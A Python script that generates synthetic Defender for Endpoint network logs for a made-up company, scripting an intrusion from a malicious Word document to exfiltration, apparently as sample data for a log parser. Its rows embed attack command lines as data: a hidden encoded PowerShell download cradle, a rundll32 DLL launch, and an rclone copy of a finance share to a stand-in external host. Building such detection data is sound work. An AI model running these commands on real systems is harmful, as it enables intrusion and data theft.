"""Synthetic Microsoft Defender for Endpoint network sample (fictional company, reserved addresses).

Halden Logistics: ten workstations, a domain controller, a file server, a SQL server and a web
server, all onboarded to Defender for Endpoint. Exports follow Microsoft's documented columns
(DeviceNetworkEvents / DeviceNetworkInfo, see vulnflow/parsers/mde.py):

* ``DeviceNetworkEvents.csv``: advanced hunting results downloaded from the Defender portal;
* ``DeviceNetworkInfo.csv``: the adapters and addresses of each device;
* ``eventhub_web01.json``: the web server's rows as the streaming API delivers them to an Event Hub.

Storyline (all names, users and addresses are made up; outside addresses are documentation ranges):
a user on hl-ws04 opens an invoice, Word starts PowerShell, which beacons to 198.51.100.77
(cdn-sync.example.net) every five minutes; the operator sweeps the server subnet for SMB, copies a
service to the file server (PsExec-style, port 445), RDPs to the SQL server, and rclone on the file
server uploads to 203.0.113.50 (files.example.org). The web server takes ordinary HTTPS traffic and
failed RDP attempts from the internet.
"""
from __future__ import annotations

import csv
import hashlib
import json
import os
import random
from datetime import datetime, timedelta, timezone

START = datetime(2026, 11, 30, 13, 0, tzinfo=timezone.utc)
EVENT_COLUMNS = [
    "Timestamp", "DeviceId", "DeviceName", "ActionType", "RemoteIP", "RemotePort", "RemoteUrl", "LocalIP",
    "LocalPort", "Protocol", "LocalIPType", "RemoteIPType", "InitiatingProcessSHA1", "InitiatingProcessSHA256",
    "InitiatingProcessMD5", "InitiatingProcessFileName", "InitiatingProcessFileSize",
    "InitiatingProcessVersionInfoCompanyName", "InitiatingProcessVersionInfoProductName",
    "InitiatingProcessVersionInfoProductVersion", "InitiatingProcessVersionInfoInternalFileName",
    "InitiatingProcessVersionInfoOriginalFileName", "InitiatingProcessVersionInfoFileDescription",
    "InitiatingProcessId", "InitiatingProcessCommandLine", "InitiatingProcessCreationTime",
    "InitiatingProcessFolderPath", "InitiatingProcessParentFileName", "InitiatingProcessParentId",
    "InitiatingProcessParentCreationTime", "InitiatingProcessAccountDomain", "InitiatingProcessAccountName",
    "InitiatingProcessAccountSid", "InitiatingProcessAccountUpn", "InitiatingProcessAccountObjectId",
    "InitiatingProcessIntegrityLevel", "InitiatingProcessTokenElevation", "ReportId", "AppGuardContainerId",
    "AdditionalFields", "InitiatingProcessSessionId", "IsInitiatingProcessRemoteSession",
    "InitiatingProcessRemoteSessionDeviceName", "InitiatingProcessRemoteSessionIP", "InitiatingProcessUniqueId"]
INFO_COLUMNS = ["Timestamp", "DeviceId", "DeviceName", "NetworkAdapterName", "MacAddress", "NetworkAdapterType",
                "NetworkAdapterStatus", "TunnelType", "ConnectedNetworks", "DnsAddresses", "IPv4Dhcp", "IPv6Dhcp",
                "DefaultGateways", "IPAddresses", "ReportId", "NetworkAdapterVendor", "OnboardingStatus",
                "NetworkAdapterDnsSuffix"]
DOMAIN = "halden.example"
DEVICES = {f"hl-ws{n:02d}": f"10.20.1.{10 + n}" for n in range(1, 11)}
DEVICES.update({"hl-dc01": "10.20.0.10", "hl-fs01": "10.20.0.20", "hl-sql01": "10.20.0.30", "hl-web01": "10.20.2.10"})
USERS = {f"hl-ws{n:02d}": u for n, u in enumerate(
    ["", "aberg", "lnyqvist", "tsande", "mkovac", "rholm", "eaas", "jdahl", "kfoss", "nvik", "pstrand"]) if n}
C2, C2_HOST = "198.51.100.77", "cdn-sync.example.net"
EXFIL, EXFIL_HOST = "203.0.113.50", "files.example.org"
CLOUD = ["192.0.2.10", "192.0.2.24", "192.0.2.80", "198.51.100.12", "198.51.100.40"]
CLOUD_HOSTS = {"192.0.2.10": "login.example.com", "192.0.2.24": "outlook.example.com",
               "192.0.2.80": "teams.example.com", "198.51.100.12": "update.example.com",
               "198.51.100.40": "cdn.example.com"}
PROC = {  # file name -> (folder, sha1, company)
    "chrome.exe": (r"C:\Program Files\Google\Chrome\Application\chrome.exe", "a1" * 20, "Google LLC"),
    "OneDrive.exe": (r"C:\Program Files\Microsoft OneDrive\OneDrive.exe", "b2" * 20, "Microsoft Corporation"),
    "svchost.exe": (r"C:\Windows\System32\svchost.exe", "c3" * 20, "Microsoft Corporation"),
    "lsass.exe": (r"C:\Windows\System32\lsass.exe", "d4" * 20, "Microsoft Corporation"),
    "System": ("", "", ""),
    "powershell.exe": (r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe", "e5" * 20, "Microsoft Corporation"),
    "rundll32.exe": (r"C:\Windows\System32\rundll32.exe", "f6" * 20, "Microsoft Corporation"),
    "mstsc.exe": (r"C:\Windows\System32\mstsc.exe", "a7" * 20, "Microsoft Corporation"),
    "rclone.exe": (r"C:\ProgramData\sync\rclone.exe", "9e1c3b7d55a0f4c2e8b6d1a3f5c7e9b2d4f6a8c0", "https://rclone.org"),
    "w3wp.exe": (r"C:\Windows\System32\inetsrv\w3wp.exe", "b8" * 20, "Microsoft Corporation"),
    "sqlservr.exe": (r"C:\Program Files\Microsoft SQL Server\MSSQL16.MSSQLSERVER\MSSQL\Binn\sqlservr.exe", "c9" * 20, "Microsoft Corporation"),
}
ENC = "SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkA"


def _devid(name: str) -> str:
    return hashlib.sha1(name.encode()).hexdigest()        # 40 hex characters, like a real DeviceId


def _iso(ts: datetime) -> str:
    return ts.strftime("%Y-%m-%dT%H:%M:%S.") + f"{ts.microsecond:06d}0Z"


class _Rows:
    def __init__(self, rng):
        self.rng, self.events, self.report = rng, [], 1000

    def add(self, ts, device, action, remote, rport, local_port=None, proc="chrome.exe", cmd=None,
            user=None, url="", proto="Tcp", parent="explorer.exe", extra=None, local=None):
        self.report += 1
        local = local or DEVICES[device]
        folder, sha1, company = PROC[proc]
        if user is None:
            user = USERS.get(device, "")
        system = proc in ("System", "svchost.exe", "lsass.exe", "w3wp.exe", "sqlservr.exe") or not user
        acct_dom, acct = ("nt authority", "system") if system else ("halden", user)
        lport = local_port if local_port is not None else self.rng.randint(49152, 65535)
        priv = lambda ip: "Private" if ip.startswith("10.") else "Public"
        self.events.append({
            "Timestamp": _iso(ts), "DeviceId": _devid(device), "DeviceName": f"{device}.{DOMAIN}",
            "ActionType": action, "RemoteIP": remote, "RemotePort": rport if rport is not None else "",
            "RemoteUrl": url, "LocalIP": local, "LocalPort": lport, "Protocol": proto,
            "LocalIPType": priv(local), "RemoteIPType": priv(remote) if remote else "",
            "InitiatingProcessSHA1": sha1, "InitiatingProcessSHA256": "", "InitiatingProcessMD5": "",
            "InitiatingProcessFileName": proc, "InitiatingProcessFileSize": 1024 * self.rng.randint(80, 4000) if sha1 else "",
            "InitiatingProcessVersionInfoCompanyName": company, "InitiatingProcessVersionInfoProductName": "",
            "InitiatingProcessVersionInfoProductVersion": "", "InitiatingProcessVersionInfoInternalFileName": "",
            "InitiatingProcessVersionInfoOriginalFileName": proc if sha1 else "",
            "InitiatingProcessVersionInfoFileDescription": "", "InitiatingProcessId": self.rng.randint(400, 12000),
            "InitiatingProcessCommandLine": cmd if cmd is not None else (f'"{proc}"' if sha1 else ""),
            "InitiatingProcessCreationTime": _iso(ts - timedelta(minutes=30)), "InitiatingProcessFolderPath": folder,
            "InitiatingProcessParentFileName": parent if sha1 else "", "InitiatingProcessParentId": self.rng.randint(400, 12000),
            "InitiatingProcessParentCreationTime": _iso(ts - timedelta(hours=1)),
            "InitiatingProcessAccountDomain": acct_dom, "InitiatingProcessAccountName": acct,
            "InitiatingProcessAccountSid": "S-1-5-18" if system else f"S-1-5-21-1004336348-1177238915-682003330-{1100 + sum(map(ord, user))}",
            "InitiatingProcessAccountUpn": "" if system else f"{user}@{DOMAIN}", "InitiatingProcessAccountObjectId": "",
            "InitiatingProcessIntegrityLevel": "System" if system else "Medium",
            "InitiatingProcessTokenElevation": "TokenElevationTypeDefault", "ReportId": self.report,
            "AppGuardContainerId": "", "AdditionalFields": json.dumps(extra) if extra else "",
            "InitiatingProcessSessionId": 0 if system else 2, "IsInitiatingProcessRemoteSession": "false",
            "InitiatingProcessRemoteSessionDeviceName": "", "InitiatingProcessRemoteSessionIP": "",
            "InitiatingProcessUniqueId": str(self.rng.randint(10**15, 10**16))})
        return lport


def _events(rng) -> tuple[list[dict], list[dict]]:
    r = _Rows(rng)
    end = START + timedelta(hours=6)
    t = lambda: START + timedelta(seconds=rng.randint(0, 6 * 3600))
    # ordinary days: browsers, sync clients, domain services
    for dev in [d for d in DEVICES if d.startswith("hl-ws")]:
        for _ in range(rng.randint(14, 22)):
            ip = rng.choice(CLOUD)
            proc = rng.choice(["chrome.exe", "chrome.exe", "OneDrive.exe"])
            r.add(t(), dev, "ConnectionSuccess", ip, 443, proc=proc, url=CLOUD_HOSTS[ip],
                  parent="explorer.exe" if proc == "chrome.exe" else "userinit.exe")
        for port, proc in ((445, "System"), (88, "lsass.exe"), (389, "lsass.exe"), (53, "svchost.exe")):
            for _ in range(rng.randint(2, 4)):
                r.add(t(), dev, "ConnectionSuccess", DEVICES["hl-dc01"], port, proc=proc, user="",
                      proto="Udp" if port == 53 else "Tcp")
        for _ in range(rng.randint(1, 3)):
            r.add(t(), dev, "ConnectionSuccess", DEVICES["hl-fs01"], 445, proc="System", user="")
    for _ in range(12):
        r.add(t(), "hl-sql01", "ConnectionSuccess", DEVICES["hl-dc01"], 389, proc="lsass.exe", user="")
    # the web server: HTTPS from the internet, and RDP guessing that never connects
    web = _Rows(rng)
    web.report = 50000
    for _ in range(60):
        src = f"203.0.113.{rng.randint(100, 220)}"
        web.add(t(), "hl-web01", "InboundConnectionAccepted", src, rng.randint(49152, 65535), local_port=443,
                proc="System", user="")
    for i in range(18):
        web.add(START + timedelta(minutes=40, seconds=i * 7), "hl-web01", "ConnectionAttempt", "192.0.2.199",
                rng.randint(40000, 60000), local_port=3389, proc="svchost.exe", user="")
    web.add(START + timedelta(minutes=5), "hl-web01", "ListeningConnectionCreated", "", None, local_port=443,
            proc="System", user="")
    for _ in range(8):
        web.add(t(), "hl-web01", "ConnectionSuccess", DEVICES["hl-sql01"], 1433, proc="w3wp.exe", user="")

    # the intrusion on hl-ws04
    ws4 = "hl-ws04"
    t0 = START + timedelta(hours=1, minutes=12)
    ps_cmd = f"powershell.exe -nop -w hidden -enc {ENC}"
    beacon = t0
    while beacon < end:
        port = r.add(beacon, ws4, "ConnectionRequest", C2, 443, proc="powershell.exe", cmd=ps_cmd,
                     parent="WINWORD.EXE", url=C2_HOST)
        r.add(beacon + timedelta(milliseconds=180), ws4, "ConnectionSuccess", C2, 443, local_port=port,
              proc="powershell.exe", cmd=ps_cmd, parent="WINWORD.EXE", url=C2_HOST)
        beacon += timedelta(minutes=5, seconds=rng.randint(-20, 20))
    r.add(t0 + timedelta(seconds=1), ws4, "HttpConnectionInspected", C2, 443, proc="powershell.exe", cmd=ps_cmd,
          parent="WINWORD.EXE", extra={"direction": "Out", "host": C2_HOST, "method": "GET",
                                       "uri": "/api/v2/check", "user_agent": "Mozilla/5.0 (Windows NT; Windows NT 10.0)",
                                       "status_code": 200})
    r.add(t0 - timedelta(seconds=2), ws4, "DnsConnectionInspected", DEVICES["hl-dc01"], 53, proto="Udp",
          proc="powershell.exe", cmd=ps_cmd, parent="WINWORD.EXE",
          extra={"direction": "Out", "query": C2_HOST, "qtype_name": "A", "answers": [C2]})
    stage = t0 + timedelta(minutes=34)
    dll_cmd = r'rundll32.exe C:\Users\Public\msupd.dll,Start'
    for i in range(10):
        r.add(stage + timedelta(minutes=i * 9), ws4, "ConnectionSuccess", C2, 8443, proc="rundll32.exe",
              cmd=dll_cmd, parent="powershell.exe", url=C2_HOST)
    r.add(stage, ws4, "ListeningConnectionCreated", "", None, local_port=4444, proc="rundll32.exe",
          cmd=dll_cmd, parent="powershell.exe")
    # SMB sweep of the server subnet: most addresses never answer
    sweep = stage + timedelta(minutes=12)
    for host in range(1, 60):
        ip = f"10.20.0.{host}"
        known = ip in DEVICES.values()
        r.add(sweep + timedelta(milliseconds=host * 300), ws4, "ConnectionSuccess" if known else "ConnectionFailed",
              ip, 445, proc="powershell.exe", cmd=ps_cmd, parent="WINWORD.EXE")
    # service copied to the file server, then RDP to the SQL server
    lat = sweep + timedelta(minutes=8)
    for i in range(4):
        p = r.add(lat + timedelta(seconds=i * 20), ws4, "ConnectionSuccess", DEVICES["hl-fs01"], 445, proc="System", user="")
        r.add(lat + timedelta(seconds=i * 20), "hl-fs01", "InboundConnectionAccepted", DEVICES[ws4], p,
              local_port=445, proc="System", user="")
    rdp = lat + timedelta(minutes=6)
    p = r.add(rdp, ws4, "ConnectionSuccess", DEVICES["hl-sql01"], 3389, proc="mstsc.exe",
              cmd=f'"mstsc.exe" /v:hl-sql01.{DOMAIN}', parent="powershell.exe")
    r.add(rdp, "hl-sql01", "InboundConnectionAccepted", DEVICES[ws4], p, local_port=3389, proc="svchost.exe", user="")
    # rclone on the file server uploads to an outside host
    ex = rdp + timedelta(minutes=25)
    rc_cmd = r'rclone.exe copy D:\Shares\Finance remote:backup --transfers 8 --no-check-certificate'
    for i in range(16):
        r.add(ex + timedelta(seconds=i * 40), "hl-fs01", "ConnectionSuccess", EXFIL, 443, proc="rclone.exe",
              cmd=rc_cmd, parent="cmd.exe", user="svc_backup", url=EXFIL_HOST)
    return r.events, web.events


def _info() -> list[dict]:
    rows = []
    for n, (dev, ip) in enumerate(sorted(DEVICES.items()), 1):
        gw = ip.rsplit(".", 1)[0] + ".1"
        rows.append({
            "Timestamp": _iso(START), "DeviceId": _devid(dev), "DeviceName": f"{dev}.{DOMAIN}",
            "NetworkAdapterName": "Ethernet0", "MacAddress": f"00-15-5D-14-{n // 256:02X}-{n % 256:02X}",
            "NetworkAdapterType": "Ethernet", "NetworkAdapterStatus": "Up", "TunnelType": "",
            "ConnectedNetworks": json.dumps([{"Name": DOMAIN, "Category": "Domain", "Description": DOMAIN,
                                              "IsConnectedToInternet": True}]),
            "DnsAddresses": json.dumps(["10.20.0.10"]), "IPv4Dhcp": "" if dev[3:5] != "ws" else "10.20.0.10",
            "IPv6Dhcp": "", "DefaultGateways": json.dumps([gw]),
            "IPAddresses": json.dumps([{"IPAddress": ip, "SubnetPrefix": 24, "AddressType": "Private"},
                                       {"IPAddress": f"fe80::215:5dff:fe14:{n:x}", "SubnetPrefix": 64,
                                        "AddressType": "LinkLocal"}]),
            "ReportId": 900 + n, "NetworkAdapterVendor": "Microsoft", "OnboardingStatus": "Onboarded",
            "NetworkAdapterDnsSuffix": DOMAIN})
    return rows


def generate(outdir: str, seed: int = 11) -> list[str]:
    rng = random.Random(seed)
    os.makedirs(outdir, exist_ok=True)
    events, web = _events(rng)
    events.sort(key=lambda e: e["Timestamp"], reverse=True)           # the portal lists newest first
    out = []
    path = os.path.join(outdir, "DeviceNetworkEvents.csv")
    with open(path, "w", newline="", encoding="utf-8") as fh:
        w = csv.DictWriter(fh, EVENT_COLUMNS)
        w.writeheader()
        w.writerows(events)
    out.append(path)
    path = os.path.join(outdir, "DeviceNetworkInfo.csv")
    with open(path, "w", newline="", encoding="utf-8") as fh:
        w = csv.DictWriter(fh, INFO_COLUMNS)
        w.writeheader()
        w.writerows(_info())
    out.append(path)
    path = os.path.join(outdir, "eventhub_web01.json")
    web.sort(key=lambda e: e["Timestamp"])
    records = []
    for e in web:
        props = dict(e)
        props["AdditionalFields"] = json.loads(props["AdditionalFields"]) if props["AdditionalFields"] else None
        for k in ("RemotePort", "LocalPort", "InitiatingProcessId", "ReportId"):
            props[k] = int(props[k]) if props[k] != "" else None
        records.append({"time": props["Timestamp"], "tenantId": "00000000-0000-0000-0000-000000000000",
                        "category": "AdvancedHunting-DeviceNetworkEvents", "properties": props})
    with open(path, "w", encoding="utf-8") as fh:
        # one Event Hub message per line, as a capture or a consumer writing NDJSON stores them
        for i in range(0, len(records), 20):
            fh.write(json.dumps({"records": records[i:i + 20]}) + "\n")
    out.append(path)
    return out


if __name__ == "__main__":
    import sys
    for p in generate(sys.argv[1] if len(sys.argv) > 1 else "samples/mde_endpoint_network"):
        print(p)
